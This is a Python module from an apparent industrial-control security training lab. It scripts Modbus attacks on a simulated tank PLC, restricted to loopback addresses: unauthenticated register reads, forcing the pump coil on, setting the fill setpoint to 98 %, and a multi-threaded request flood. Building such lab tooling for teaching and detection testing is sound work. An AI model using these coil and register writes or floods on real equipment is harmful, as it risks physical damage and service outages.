"""Lab-only Modbus attacks against the console's own simulated tank (start it with --admin --modbus first).

    python "FAULT OR ATTACK.py" --modbus-attack scan     look around: read the tank PLC, then touch the decoy
    python "FAULT OR ATTACK.py" --modbus-attack pump     force the pump ON over Modbus, then let go
    python "FAULT OR ATTACK.py" --modbus-attack fill     raise the fill level to 98 %, then put it back
    python "FAULT OR ATTACK.py" --modbus-attack flood    send far more requests than the PLC can answer

By default the attacks come from 127.0.0.66, a second address on this same laptop, so the console sees them as
a different machine. --from 127.0.0.1 plays a compromised engineering workstation (a KNOWN host) instead:
the network check then stays quiet, and the physics checks have to catch it.

Safety: this only ever talks to this computer's own loopback addresses (127.x.x.x). It refuses anything else.
Never point attack tools at real equipment or at networks you do not own.
"""

from __future__ import annotations

import ipaddress
import threading
import time

from . import protocol as mb
from .lab import LOOPBACK_ATTACKER

ATTACKS = ("scan", "pump", "fill", "flood")


def _loopback(address: str) -> bool:
    try:
        return ipaddress.ip_address(address).is_loopback
    except ValueError:
        return address == "localhost"


def _level(value: int) -> str:
    return "no reading" if value == mb.NO_READING else f"{value / 10:.1f} %"


def run(kind: str, host: str = "127.0.0.1", port: int = 5020, decoy_port: int = 5021,
        source_ip: str = LOOPBACK_ATTACKER, duration: float = 90.0, say=print) -> None:
    if kind not in ATTACKS:
        raise ValueError(f"Unknown Modbus attack {kind!r}. Choose from {list(ATTACKS)}")
    if not _loopback(host) or not _loopback(source_ip):
        raise ValueError("Lab only: the target and --from must both be loopback addresses (127.x.x.x). "
                         "This tool never talks to real equipment.")
    say(f"Lab attacker at {source_ip} -> tank PLC {host}:{port}")

    try:
        plc = mb.Client(host, port, source_ip)
    except OSError as e:
        raise ConnectionError(f"Cannot reach the tank PLC at {host}:{port}. Start the console first: "
                              f'python "FAULT OR ATTACK.py" --admin --modbus  ({e})') from e
    with plc:
        if kind == "scan":
            _scan(plc, host, decoy_port, source_ip, say)
        elif kind == "pump":
            _pump(plc, duration, say)
        elif kind == "fill":
            _fill(plc, duration, say)
        else:
            plc.close()
            _flood(host, port, source_ip, min(duration, 30.0), say)


def _scan(plc: mb.Client, host: str, decoy_port: int, source_ip: str, say) -> None:
    say("Step 1: read the tank PLC. Modbus has no login, so anyone who can reach it can read it.")
    regs = plc.read_input(0, 4)
    bits = plc.read_discrete(0, 5)
    say(f"  sensor A {_level(regs[0])}, sensor B {_level(regs[1])}, pump command {'ON' if bits[0] else 'OFF'}, "
        f"fill level {plc.read_holding(0)[0] / 10:.1f} %")
    say(f"Step 2: look for other PLCs on the network ({host}:{decoy_port}).")
    try:
        with mb.Client(host, decoy_port, source_ip) as other:
            say(f"  found one: registers {other.read_holding(0, 2)}. (This is the DECOY. The console now knows.)")
    except OSError:
        say("  nothing answers there (is the decoy turned off?)")


def _watch(plc: mb.Client, duration: float, say) -> None:
    end = time.time() + duration
    while time.time() < end:
        regs = plc.read_input(0, 1)
        say(f"  level {_level(regs[0])}")
        time.sleep(min(5.0, max(0.0, end - time.time())))


def _pump(plc: mb.Client, duration: float, say) -> None:
    say("Force the pump ON: write coil 0 = 1. The controller still thinks the pump is OFF.")
    plc.write_coil(0, True)
    try:
        _watch(plc, duration, say)
    finally:
        plc.write_coil(0, False)
        say("Let go: coil 0 = 0.")


def _fill(plc: mb.Client, duration: float, say) -> None:
    before = plc.read_holding(0)[0]
    say(f"Raise the fill level from {before / 10:.1f} % to 98.0 %: write holding register 0 = 980. "
        "The controller obeys, so it fills the tank almost to the top.")
    plc.write_register(0, 980)
    try:
        _watch(plc, duration, say)
    finally:
        plc.write_register(0, before)
        say(f"Put it back: holding register 0 = {before}.")


def _flood(host: str, port: int, source_ip: str, duration: float, say) -> None:
    say(f"Flood the PLC with read requests for {duration:.0f} s from 4 connections.")
    sent = [0] * 4
    stop = time.time() + duration

    def worker(i: int) -> None:
        with mb.Client(host, port, source_ip) as c:
            while time.time() < stop:
                c.read_input(0, 1)
                sent[i] += 1

    threads = [threading.Thread(target=worker, args=(i,), daemon=True) for i in range(4)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    say(f"  sent {sum(sent)} requests, about {sum(sent) / duration:.0f} per second.")
